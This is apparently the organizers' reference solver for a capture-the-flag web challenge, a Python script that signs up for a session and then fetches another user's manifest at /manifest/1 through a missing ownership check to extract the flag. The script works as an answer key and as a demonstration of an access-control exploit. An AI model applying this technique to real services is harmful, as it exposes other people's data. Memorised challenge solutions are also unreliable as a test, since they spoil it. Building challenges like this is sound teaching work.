#!/usr/bin/env python3
"""
Reference solver for The Harbourmaster's Manifest. NEVER shipped to players.

Usage:   python3 solution/solve.py http://127.0.0.1:8080
Exit 0 + prints the flag when solved, exit 1 otherwise. Organizers run this
against every challenge before the event as a health check, so keep it working
and non-interactive.

Uses only the Python standard library, so it runs anywhere without pip install.
"""

import http.cookiejar
import re
import sys
import urllib.parse
import urllib.request

FLAG_RE = re.compile(r"DeeCTF\{[^}]+\}")  # AUTHOR: matches any DeeCTF{...} flag


def solve(base):
    # Keep the session cookie between requests, like a browser.
    opener = urllib.request.build_opener(
        urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar())
    )

    # Step 1: sign the harbour book -> the server gives us a session and our own manifest.
    data = urllib.parse.urlencode({"crew": "Solver", "ship": "Checker"}).encode()
    mine = opener.open(base + "/", data=data, timeout=10)
    print("[*] our manifest:", mine.geturl())

    # Step 2 (the bug): request manifest #1, which isn't ours. No ownership check.
    page = opener.open(base + "/manifest/1", timeout=10).read().decode()
    found = FLAG_RE.search(page)
    if not found:
        print("[-] no flag on /manifest/1")
        return None
    return found.group(0)


if __name__ == "__main__":
    target = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8080").rstrip("/")
    flag = solve(target)
    print(f"[+] FLAG: {flag}" if flag else "[-] FAILED")
    sys.exit(0 if flag else 1)
